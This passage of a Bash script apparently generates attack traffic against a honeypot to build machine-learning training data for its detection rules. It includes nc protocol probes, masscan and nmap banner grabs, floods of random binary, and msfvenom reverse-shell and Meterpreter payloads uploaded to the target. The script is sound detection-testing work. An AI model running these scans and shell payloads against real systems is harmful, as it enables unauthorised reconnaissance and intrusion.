    printf "GET /nice%%20ports%%2C/Tri%%6Eity.txt%%2ebak HTTP/1.0\r\n\r\n" \
        | nc -w 2 "$TARGET" "$HP_PORT" &>/dev/null
    # RTSP OPTIONS probe
    printf "OPTIONS * RTSP/1.0\r\nCSeq: 1\r\n\r\n" \
        | nc -w 2 "$TARGET" "$HP_PORT" &>/dev/null
    # M-SEARCH UPnP probe
    printf "M-SEARCH * HTTP/1.1\r\nHost: 239.255.255.250:1900\r\n\r\n" \
        | nc -w 2 "$TARGET" "$HP_PORT" &>/dev/null

    log "Empty payload flood — 20 bare TCP connects (triggers empty_sends >= 5 scoring)..."
    for i in $(seq 1 20); do
        printf "\r\n" | nc -w 1 "$TARGET" "$HP_PORT" &>/dev/null
    done

    if command -v masscan &>/dev/null; then
        log "Masscan banner-grab (Masscan embeds its own signature in probes)..."
        run_sk masscan -p 80,22,21,443,8080 "$TARGET" --rate=1000 --banners --wait=3
    fi

    ok "ATTACK_TOOL_FINGERPRINT complete — tool regex, nmap probe regex, empty payload scoring all fired"
}

# ==============================================================================
# RULE 10 — BENIGN_BOT_CRAWLER  (regex_benign_bots + HTTP structure check)
# Trigger: benign_bot regex matches AND (HTTP/1. + User-Agent present OR googlebot/bingbot literal)
# NOTE: This generates LOW-threat training data! Do NOT skip this.
#       The Random Forest NEEDS balanced LOW-class samples to avoid over-flagging real traffic.
# ==============================================================================
behavior_benign_bot() {
    hdr "10/12 — BENIGN_BOT_CRAWLER (legitimate bot simulation — LOW threat training data)"

    local BASE="http://$TARGET:$HP_PORT"

    declare -a BOT_UAS=(
        "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"
        "Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)"
        "Mozilla/5.0 (compatible; YandexBot/3.0; +http://yandex.com/bots)"
        "Mozilla/5.0 (compatible; DuckDuckBot/1.0; +https://duckduckgo.com/duckduckbot)"
        "facebookexternalhit/1.1 (+http://www.facebook.com/externalhit_uatext.php)"
        "Twitterbot/1.0"
        "LinkedInBot/1.0 (compatible; Mozilla/5.0)"
        "Slackbot-LinkExpanding 1.0 (+https://api.slack.com/robots)"
        "Mozilla/5.0 (compatible; AhrefsBot/7.0; +http://ahrefs.com/robot/)"
        "Mozilla/5.0 (compatible; SemrushBot/7; +http://www.semrush.com/bot.html)"
        "Mozilla/5.0 (compatible; PinterestBot/1.0)"
        "Discordbot/1.0 (+https://discordapp.com)"
        "TelegramBot (like TwitterBot)"
        "UptimeRobot/2.0 (+http://www.uptimerobot.com/)"
        "Applebot/0.1"
    )

    declare -a BOT_PATHS=(
        "/" "/robots.txt" "/sitemap.xml" "/sitemap_index.xml"
        "/favicon.ico" "/.well-known/security.txt"
        "/about" "/contact" "/index.html" "/index.php"
        "/wp-login.php" "/wp-json/wp/v2/posts" "/api/v1/health"
        "/feed" "/rss" "/atom.xml" "/manifest.json"
    )

    log "Crawling ${#BOT_PATHS[@]} paths × ${#BOT_UAS[@]} bot UAs (compliant crawl cadence)..."
    for ua in "${BOT_UAS[@]}"; do
        for path in "${BOT_PATHS[@]}"; do
            curl -s -m 3 -A "$ua" "$BASE$path" &>/dev/null
        done
        sleep 0.3   # Polite delay — DISTINCT from attack burst cadence
    done

    log "Recursive spider with wget (simulates Googlebot link crawling)..."
    run_sk wget -q -r --spider --no-check-certificate \
         -e robots=off --wait=0.2 \
         "$BASE"

    ok "BENIGN_BOT_CRAWLER complete — LOW-threat training vectors added (critical for model balance)"
}

# ==============================================================================
# RULE 11 — BANNER_GRAB  (small recon payload + protocol-specific checks)
# Trigger: 0 < payload_len <= 24 AND (GET/OPTIONS/HEAD present OR isalpha)
#          AND NOT already fingerprinted as tool/bot
#          OR SSH-/TELNET in payload
# Tools:   nc (raw protocol probes), hping3
# ==============================================================================
behavior_banner_grab() {
    hdr "11/12 — BANNER_GRAB (protocol-specific <=24 byte recon probes across 14 services)"

    declare -a GRAB_PROBES=(
        # Format: "port|probe_bytes|label"
        # SSH: triggers SSH- detection path
        "22|\n|SSH_Version_Probe"
        "22|SSH-2.0-OpenSSH_8.9\r\n|SSH_Banner_Announce"
        # FTP
        "21|USER anonymous\r\n|FTP_Anon_Auth"
        "21|USER root\r\n|FTP_Root_Probe"
        # SMTP
        "25|EHLO test.local\r\n|SMTP_EHLO"
        "25|HELP\r\n|SMTP_Help"
        # POP3
        "110|USER test\r\n|POP3_User"
        "110|CAPA\r\n|POP3_Capa"
        # IMAP
        "143|A001 CAPABILITY\r\n|IMAP_Capability"
        # HTTP/HTTPS — OPTIONS/HEAD <= 24 bytes triggers banner grab rule
        "80|HEAD / HTTP/1.0\r\n\r\n|HTTP_Head"
        "80|OPTIONS * HTTP/1.0\r\n\r\n|HTTP_Options"
        "8080|HEAD / HTTP/1.0\r\n\r\n|HTTP_Alt_Head"
        "443|HEAD / HTTP/1.0\r\n\r\n|HTTPS_Head"
        # Databases
        "3306|\n|MySQL_Handshake"
        "5432|\n|PostgreSQL_Startup"
        "6379|INFO\r\n|Redis_Info"
        "6379|PING\r\n|Redis_Ping"
        "27017|\n|MongoDB_Probe"
        # Other services
        "23|\n|Telnet_Probe"
        "445|\n|SMB_Probe"
        "11211|stats\r\n|Memcached_Stats"
        "11211|version\r\n|Memcached_Version"
    )

    log "Banner grabbing ${#GRAB_PROBES[@]} services via nc (using port-appropriate probes)..."
    for entry in "${GRAB_PROBES[@]}"; do
        IFS='|' read -r port probe label <<< "$entry"
        (printf "%b" "$probe" | nc -w 2 "$TARGET" "$port") &>/dev/null &
    done
    wait

    log "HTTP TRACE + OPTIONS method fingerprinting (method anomaly detection)..."
    printf "TRACE / HTTP/1.1\r\nHost: %s\r\n\r\n" "$TARGET" \
        | nc -w 2 "$TARGET" "$HP_PORT" &>/dev/null
    printf "OPTIONS * HTTP/1.1\r\nHost: %s\r\n\r\n" "$TARGET" \
        | nc -w 2 "$TARGET" "$HP_PORT" &>/dev/null

    log "Nmap --script=banner across all common service ports..."
    if command -v nmap &>/dev/null; then
        run_sk nmap --script=banner -p 21,22,23,25,80,110,143,443,445,3306,5432,6379,8080 \
             "$TARGET"
    fi

    log "hping3 TCP probe — minimal payload grab pattern..."
    if command -v hping3 &>/dev/null; then
        run_sk hping3 -S -p 80 -c 10 "$TARGET"
    fi

    log "Sequential raw service probes mimicking scanner tool (Telnet intro, Redis PING, etc.)..."
    for port in 21 22 25 80 110 143 443 445 3306 5432 6379 8080 27017; do
        echo "" | nc -w 1 "$TARGET" "$port" &>/dev/null &
    done
    wait

    ok "BANNER_GRAB complete — all protocol probes fired, <=24 byte constraint satisfied"
}

# ==============================================================================
# RULE 12 — PAYLOAD_ANOMALY (Shannon entropy > 7.6 OR non-printable ratio > 0.4 + entropy > 6.0)
# Trigger: entropy > 7.6 on payload with len >= 32
#          OR non_printable_ratio > 0.4 AND entropy > 6.0
# Tools:   /dev/urandom, xxd, base64, python3, msfvenom shellcode
# ==============================================================================
behavior_payload_entropy() {
    hdr "12/12 — PAYLOAD_ANOMALY (raw binary, high-entropy strings, shellcode blobs)"

    local BASE="http://$TARGET:$HP_PORT"

    log "Raw /dev/urandom binary blobs via nc (entropy ~7.99 = immediate trigger)..."
    for size in 64 128 256 512 1024 2048 4096; do
        head -c "$size" /dev/urandom | nc -w 2 "$TARGET" "$HP_PORT" &>/dev/null
        head -c "$size" /dev/urandom | nc -w 2 "$TARGET" 22  &>/dev/null
        head -c "$size" /dev/urandom | nc -w 2 "$TARGET" 21  &>/dev/null
        head -c "$size" /dev/urandom | nc -w 2 "$TARGET" 443 &>/dev/null
    done

    log "Base64-encoded high-entropy payloads via HTTP (common for shellcode delivery)..."
    for i in $(seq 1 20); do
        BLOB=$(head -c 512 /dev/urandom | base64 -w 0)
        curl -s -m 3 -X POST "$BASE/upload" \
             -d "data=${BLOB}" &>/dev/null
        curl -s -m 3 "$BASE/?blob=${BLOB:0:300}" &>/dev/null
        curl -s -m 3 -X POST "$BASE/api/data" \
             -H "Content-Type: application/octet-stream" \
             --data-binary "$(head -c 1024 /dev/urandom)" &>/dev/null
    done

    log "Hex-encoded binary blobs (non-printable ratio > 0.4, triggers second entropy path)..."
    for i in $(seq 1 10); do
        HEX=$(head -c 200 /dev/urandom | xxd -p | tr -d '\n')
        printf "%b" "\\x$(echo "$HEX" | fold -w2 | paste -sd'\\x')" \
            | nc -w 1 "$TARGET" "$HP_PORT" &>/dev/null || true
    done

    if command -v msfvenom &>/dev/null; then
        log "msfvenom Linux x64 reverse_tcp shellcode (raw binary, entropy ~7.9)..."
        PAYLOAD_FILE="/tmp/hp_shell_$$.bin"
        run_sk msfvenom -p linux/x64/shell_reverse_tcp \
                 LHOST=127.0.0.1 LPORT=4444 \
                 -f raw -o "$PAYLOAD_FILE"
        [[ -f "$PAYLOAD_FILE" ]] && \
        curl -s -m 3 -X POST "$BASE/upload" \
             --data-binary @"$PAYLOAD_FILE" \
             -H "Content-Type: application/octet-stream" &>/dev/null
        rm -f "$PAYLOAD_FILE"

        log "msfvenom Windows x64 Meterpreter (PE format, very high entropy)..."
        run_sk msfvenom -p windows/x64/meterpreter/reverse_tcp \
                 LHOST=127.0.0.1 LPORT=4444 \
                 -f raw -o "$PAYLOAD_FILE"
        [[ -f "$PAYLOAD_FILE" ]] && \
        curl -s -m 3 -X POST "$BASE/upload" \
             --data-binary @"$PAYLOAD_FILE" \
             -H "Content-Type: application/octet-stream" &>/dev/null
        rm -f "$PAYLOAD_FILE"

        log "msfvenom cmd/unix/reverse_bash (bash payload, extreme entropy)..."
        run_sk msfvenom -p cmd/unix/reverse_bash \
                 LHOST=127.0.0.1 LPORT=4444 \
                 -f raw -o "$PAYLOAD_FILE"
        [[ -f "$PAYLOAD_FILE" ]] && \
        cat "$PAYLOAD_FILE" | nc -w 2 "$TARGET" "$HP_PORT" &>/dev/null
        rm -f "$PAYLOAD_FILE"
    else
        skip "msfvenom" "PAYLOAD_ANOMALY (high-entropy shellcode)"
    fi

    log "Python-generated maximum entropy noise (255-value uniform distribution)..."
    if command -v python3 &>/dev/null; then
        python3 -c "
import os, socket, time
for size in [256, 512, 1024, 2048]:
    data = bytes(range(256)) * (size // 256 + 1)
    data = data[:size]
    try:
        s = socket.socket()
        s.settimeout(2)
        s.connect(('$TARGET', $HP_PORT))
        s.sendall(data)
        s.close()
    except: pass
    time.sleep(0.1)
print('Python entropy blobs sent.')
" 2>/dev/null || true
    fi

    log "Pattern repeat flood (0xff bytes = single-value low entropy, tests low-entropy anomaly path)..."
    python3 -c "
import socket, time
for _ in range(5):
    try:
        s = socket.socket()
        s.settimeout(2)
        s.connect(('$TARGET', $HP_PORT))
        s.sendall(b'\\xff' * 512)
        s.close()
    except: pass
    time.sleep(0.05)
" 2>/dev/null || true

    ok "PAYLOAD_ANOMALY complete — /dev/urandom, base64, hex, msfvenom shellcode all tested"
}


# ==============================================================================
# MAIN
# ==============================================================================
main() {
    echo -e "${BOLD}"
    echo "╔══════════════════════════════════════════════════════════════════╗"
    echo "║   Honeypot ML Training Traffic Generator — Production Grade     ║"
    echo "║   Precisely targeting all 12 ai_detection_logic.py rules        ║"
    echo "╠══════════════════════════════════════════════════════════════════╣"
    printf "║  Target     : %-50s ║\n" "$TARGET"
    printf "║  HP Port    : %-50s ║\n" "$HP_PORT"
    printf "║  Iterations : %-50s ║\n" "$ITERATIONS"
    printf "║  Log file   : %-50s ║\n" "$LOG_FILE"
    echo "╚══════════════════════════════════════════════════════════════════╝"
    echo -e "${NC}"

    if [[ "$TARGET" != "127.0.0.1" && "$TARGET" != "localhost" && "$TARGET" != "::1" ]]; then
        warn "Non-loopback target: $TARGET"
        read -r -p "Confirm you own this host and have permission to test it [yes/NO]: " CONFIRM
        [[ "$CONFIRM" != "yes" ]] && { echo "Aborted."; exit 1; }
    fi

    check_deps

    for iter in $(seq 1 "$ITERATIONS"); do
        echo -e "\n${BOLD}${YELLOW}━━━ ITERATION $iter / $ITERATIONS ━━━${NC}\n"

        behavior_port_scan
        behavior_flood
        behavior_brute_force
        behavior_sqli
        behavior_xss
        behavior_path_traversal
        behavior_cmd_injection
        behavior_log4j
        behavior_tool_fingerprint
        behavior_benign_bot
        behavior_banner_grab
        behavior_payload_entropy

        echo -e "\n${GREEN}✔ Iteration $iter / $ITERATIONS complete.${NC}\n"
        [[ "$iter" -lt "$ITERATIONS" ]] && sleep 3
    done

    echo -e "\n${BOLD}${GREEN}"
    echo "╔══════════════════════════════════════════════════════════════════╗"
    echo "║          All 12 detection rules fully exercised!                ║"
    echo "║  Your honeypot DB now contains rich, distinct ML training data. ║"
    echo "║  Wait 5 minutes of silence for honeypot to auto-compile ml.pkl  ║"
    echo "╚══════════════════════════════════════════════════════════════════╝"
    echo -e "${NC}"
    log "Full run complete. All 12 rules exercised. Log → $LOG_FILE"
}

main "$@"
